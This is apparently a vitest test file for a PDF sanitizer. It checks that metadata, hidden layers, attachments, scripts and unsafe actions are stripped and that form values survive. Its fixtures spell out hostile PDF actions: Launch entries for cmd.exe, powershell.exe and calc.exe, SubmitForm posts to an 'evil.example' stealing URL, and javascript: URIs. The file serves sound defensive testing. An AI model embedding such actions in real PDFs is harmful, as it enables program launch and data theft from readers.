import { PDFArray, PDFDict, PDFDocument, PDFHexString, PDFName, PDFString, StandardFonts } from '@cantoo/pdf-lib';
import { describe, expect, it } from 'vitest';

import { exportPdf } from '../../src/pdf/export';
import { hiddenAnnotationsOf } from '../../src/pdf/hiddenFlags';
import { loadPdf } from '../../src/pdf/document';
import { readMetadata } from '../../src/pdf/metadata';
import { openDocument } from '../engine';
import { decodedFile } from './objectModel';
import { exportPage, pageText } from './support';

describe('document sanitization bundle', () => {
  it('removes metadata, hidden annotations, hidden OCG layers, attachments, scripts, and private page keys while keeping form values', async () => {
    const doc = await PDFDocument.create();
    const context = doc.context;
    const helv = await doc.embedFont(StandardFonts.Helvetica);

    doc.setTitle('Confidential Title');
    doc.setAuthor('Private Author');

    const form = doc.getForm();
    const field = form.createTextField('ClientName');
    field.setText('Jane Doe');

    const page = doc.addPage([595, 842]);
    field.addToPage(page, { x: 72, y: 600, width: 200, height: 24 });

    // Hidden OCG layer referenced by page stream
    const hiddenOcg = context.register(
      context.obj({
        Type: 'OCG',
        Name: PDFString.of('InternalReview'),
      }),
    );
    const ocProps = context.obj({
      OCGs: [hiddenOcg],
      D: {
        OFF: [hiddenOcg],
      },
    });
    doc.catalog.set(PDFName.of('OCProperties'), ocProps);
    page.node.Resources()!.set(PDFName.of('Font'), context.obj({ F1: helv.ref }));
    page.node.Resources()!.set(PDFName.of('Properties'), context.obj({ L1: hiddenOcg }));
    page.node.set(
      PDFName.of('Contents'),
      context.stream(
        'BT /F1 14 Tf 72 740 Td (PUBLIC BODY) Tj ET /OC /L1 BDC BT /F1 14 Tf 72 700 Td (TOP SECRET LAYER) Tj ET EMC',
      ),
    );

    // Hidden annotation (bit 2 = Hidden = 2), FileAttachment annot, and Link JS action on the page
    const hiddenAnnot = context.register(
      context.obj({
        Type: 'Annot',
        Subtype: 'Text',
        Rect: [50, 50, 70, 70],
        Contents: PDFString.of('Hidden Note'),
        F: 2,
      }),
    );
    const attachmentAnnot = context.register(
      context.obj({
        Type: 'Annot',
        Subtype: 'FileAttachment',
        Rect: [90, 50, 110, 70],
        Contents: PDFString.of('Attached file'),
      }),
    );
    const linkJsAnnot = context.register(
      context.obj({
        Type: 'Annot',
        Subtype: 'Link',
        Rect: [120, 50, 200, 70],
        A: { S: 'JavaScript', JS: PDFString.of('app.alert(1)') },
      }),
    );
    const existingAnnots = page.node.lookupMaybe(PDFName.of('Annots'), PDFArray);
    if (existingAnnots) {
      existingAnnots.push(hiddenAnnot);
      existingAnnots.push(attachmentAnnot);
      existingAnnots.push(linkJsAnnot);
    } else {
      page.node.set(PDFName.of('Annots'), context.obj([hiddenAnnot, attachmentAnnot, linkJsAnnot]));
    }

    // Page associated files + page AA + Private PieceInfo
    page.node.set(PDFName.of('AF'), context.obj([context.obj({ Type: 'Filespec' })]));
    page.node.set(PDFName.of('AA'), context.obj({ O: { S: 'JavaScript', JS: PDFString.of('1+1') } }));
    page.node.set(PDFName.of('PieceInfo'), context.obj({ PrivateApp: { Data: 1 } }));

    // Catalog-level EmbeddedFiles + OpenAction (verified both directly and on export)
    doc.catalog.set(
      PDFName.of('Names'),
      context.obj({
        EmbeddedFiles: { Names: [PDFString.of('secret.txt'), context.obj({ Type: 'Filespec' })] },
        JavaScript: { Names: [PDFString.of('init'), context.obj({ S: 'JavaScript', JS: PDFHexString.fromText('app.alert(1)') })] },
      }),
    );
    doc.catalog.set(PDFName.of('OpenAction'), context.obj({ S: 'JavaScript', JS: PDFString.of('1+1') }));

    const sourceBytes = await doc.save();
    const loaded = await loadPdf(sourceBytes);

    const exported = await exportPdf([{ docId: 'a', document: loaded }], [exportPage('a', 0)], {
      formValues: { a: { ClientName: 'Jane Doe' } },
      sanitize: {
        metadata: true,
        hiddenAnnotations: true,
        hiddenLayers: true,
        attachmentsAndScripts: true,
        privateData: true,
      },
    });

    expect(exported.sanitizeReport).toBeDefined();
    expect(exported.sanitizeReport!.metadataCleared).toBe(1);
    expect(exported.sanitizeReport!.hiddenAnnotationsRemoved).toBeGreaterThanOrEqual(1);
    expect(exported.sanitizeReport!.hiddenLayersRemoved).toBe(1);
    expect(exported.sanitizeReport!.attachmentsRemoved).toBeGreaterThanOrEqual(2);
    expect(exported.sanitizeReport!.privatePageKeysRemoved).toBeGreaterThanOrEqual(1);

    const outDoc = await loadPdf(exported.bytes);
    expect(readMetadata(outDoc).title).toBe('');
    expect(readMetadata(outDoc).author).toBe('');
    expect(hiddenAnnotationsOf(outDoc)).toBe(0);
    expect(outDoc.catalog.has(PDFName.of('OCProperties'))).toBe(false);
    expect(outDoc.catalog.has(PDFName.of('OpenAction'))).toBe(false);
    expect(outDoc.getForm().getTextField('ClientName').getText()).toBe('Jane Doe');

    const visibleWords = pageText(outDoc, 0);
    expect(visibleWords).toContain('PUBLIC BODY');
    expect(visibleWords).not.toContain('TOP SECRET LAYER');
    const viewer = await openDocument(exported.bytes);
    const items = (await (await viewer.getPage(1)).getTextContent()).items as Array<{ str?: string }>;
    const readerText = items.map((item) => item.str ?? '').join(' ');
    expect(readerText).toContain('PUBLIC BODY');
    expect(readerText).not.toContain('TOP SECRET LAYER');
    await viewer.loadingTask.destroy();
    expect(decodedFile(exported.bytes)).not.toContain('TOP SECRET LAYER');
    expect(decodedFile(exported.bytes)).not.toContain('app.alert');

    // Also prove catalog-level EmbeddedFiles, JavaScript, and OpenAction removal directly via sanitizeDocument.
    const { sanitizeDocument } = await import('../../src/pdf/sanitize');
    const directDoc = await loadPdf(sourceBytes);
    const directReport = sanitizeDocument(directDoc, [], {
      metadata: true,
      hiddenAnnotations: true,
      hiddenLayers: false,
      attachmentsAndScripts: true,
      privateData: true,
    });
    expect(directReport.attachmentsRemoved).toBeGreaterThanOrEqual(2);
    expect(directReport.scriptsAndActionsRemoved).toBeGreaterThanOrEqual(3);
    expect(directDoc.catalog.has(PDFName.of('OpenAction'))).toBe(false);
    const directNames = directDoc.catalog.lookupMaybe(PDFName.of('Names'), PDFDict);
    expect(directNames?.has(PDFName.of('EmbeddedFiles'))).toBe(false);
  });

  it('strips non-JS unsafe actions, /JS without /S, unsafe /Next chains, and nested AcroForm /Kids actions while keeping safe actions', async () => {
    const doc = await PDFDocument.create();
    const context = doc.context;
    const page = doc.addPage([595, 842]);

    const launchAnnot = context.register(
      context.obj({
        Type: 'Annot',
        Subtype: 'Link',
        Rect: [10, 10, 40, 30],
        A: { S: 'Launch', F: PDFString.of('cmd.exe') },
      }),
    );
    const submitAnnot = context.register(
      context.obj({
        Type: 'Annot',
        Subtype: 'Link',
        Rect: [50, 10, 80, 30],
        A: { S: 'SubmitForm', F: PDFString.of('https://evil.example/steal') },
      }),
    );
    const importAnnot = context.register(
      context.obj({
        Type: 'Annot',
        Subtype: 'Link',
        Rect: [90, 10, 120, 30],
        A: { S: 'ImportData', F: PDFString.of('secret.fdf') },
      }),
    );
    const gotorAnnot = context.register(
      context.obj({
        Type: 'Annot',
        Subtype: 'Link',
        Rect: [130, 10, 160, 30],
        A: { S: 'GoToR', F: PDFString.of('other.pdf') },
      }),
    );
    const gotoeAnnot = context.register(
      context.obj({
        Type: 'Annot',
        Subtype: 'Link',
        Rect: [170, 10, 200, 30],
        A: { S: 'GoToE', T: { R: 'C' } },
      }),
    );
    const jsWithoutSAnnot = context.register(
      context.obj({
        Type: 'Annot',
        Subtype: 'Link',
        Rect: [210, 10, 240, 30],
        A: { JS: PDFString.of('app.alert(2)') },
      }),
    );
    const unsafeUriAnnot = context.register(
      context.obj({
        Type: 'Annot',
        Subtype: 'Link',
        Rect: [250, 10, 280, 30],
        A: { S: 'URI', URI: PDFString.of('javascript:alert(1)') },
      }),
    );
    const safeWithUnsafeNext = context.register(
      context.obj({
        Type: 'Annot',
        Subtype: 'Link',
        Rect: [290, 10, 320, 30],
        A: {
          S: 'GoTo',
          D: [page.ref, PDFName.of('Fit')],
          Next: { S: 'Launch', F: PDFString.of('calc.exe') },
        },
      }),
    );
    const safeUriAnnot = context.register(
      context.obj({
        Type: 'Annot',
        Subtype: 'Link',
        Rect: [330, 10, 360, 30],
        A: { S: 'URI', URI: PDFString.of('https://example.org/docs') },
      }),
    );

    page.node.set(
      PDFName.of('Annots'),
      context.obj([
        launchAnnot,
        submitAnnot,
        importAnnot,
        gotorAnnot,
        gotoeAnnot,
        jsWithoutSAnnot,
        unsafeUriAnnot,
        safeWithUnsafeNext,
        safeUriAnnot,
      ]),
    );

    // Nested AcroForm.Fields[].Kids[] with /AA, unsafe /A, and cycle protection
    const deepKid = context.register(
      context.obj({
        Type: 'Annot',
        Subtype: 'Widget',
        Rect: [10, 100, 100, 120],
        AA: { K: { S: 'JavaScript', JS: PDFString.of('app.alert(3)') } },
        A: { S: 'SubmitForm', F: PDFString.of('https://evil.example/form') },
      }),
    );
    const midKid = context.register(
      context.obj({
        T: PDFString.of('NestedGroup'),
        AA: { F: { S: 'Launch', F: PDFString.of('powershell.exe') } },
        Kids: [deepKid],
      }),
    );
    const parentField = context.register(
      context.obj({
        FT: 'Tx',
        T: PDFString.of('ParentField'),
        V: PDFString.of('Preserved Value'),
        Kids: [midKid],
      }),
    );
    // Introduce a cycle in Kids to verify cycle protection does not hang
    context.lookup(deepKid, PDFDict).set(PDFName.of('Kids'), context.obj([parentField]));

    doc.catalog.set(
      PDFName.of('AcroForm'),
      context.obj({
        Fields: [parentField],
      }),
    );

    const { sanitizeDocument } = await import('../../src/pdf/sanitize');
    const report = sanitizeDocument(doc, [], {
      metadata: false,
      hiddenAnnotations: false,
      hiddenLayers: false,
      attachmentsAndScripts: true,
      privateData: false,
    });

    // 7 unsafe annots + 1 unsafe /Next + 3 nested AcroForm /AA /A = 11
    expect(report.scriptsAndActionsRemoved).toBe(11);

    for (const ref of [
      launchAnnot,
      submitAnnot,
      importAnnot,
      gotorAnnot,
      gotoeAnnot,
      jsWithoutSAnnot,
      unsafeUriAnnot,
    ]) {
      expect(context.lookup(ref, PDFDict).has(PDFName.of('A'))).toBe(false);
    }

    const keptGoTo = context.lookup(safeWithUnsafeNext, PDFDict).lookup(PDFName.of('A'), PDFDict);
    expect(keptGoTo.lookup(PDFName.of('S'), PDFName).decodeText()).toBe('GoTo');
    expect(keptGoTo.has(PDFName.of('Next'))).toBe(false);

    const keptUri = context.lookup(safeUriAnnot, PDFDict).lookup(PDFName.of('A'), PDFDict);
    expect(keptUri.lookup(PDFName.of('S'), PDFName).decodeText()).toBe('URI');

    const midDict = context.lookup(midKid, PDFDict);
    const deepDict = context.lookup(deepKid, PDFDict);
    expect(midDict.has(PDFName.of('AA'))).toBe(false);
    expect(deepDict.has(PDFName.of('AA'))).toBe(false);
    expect(deepDict.has(PDFName.of('A'))).toBe(false);
    expect(context.lookup(parentField, PDFDict).lookup(PDFName.of('V'), PDFString).decodeText()).toBe(
      'Preserved Value',
    );
  });
});
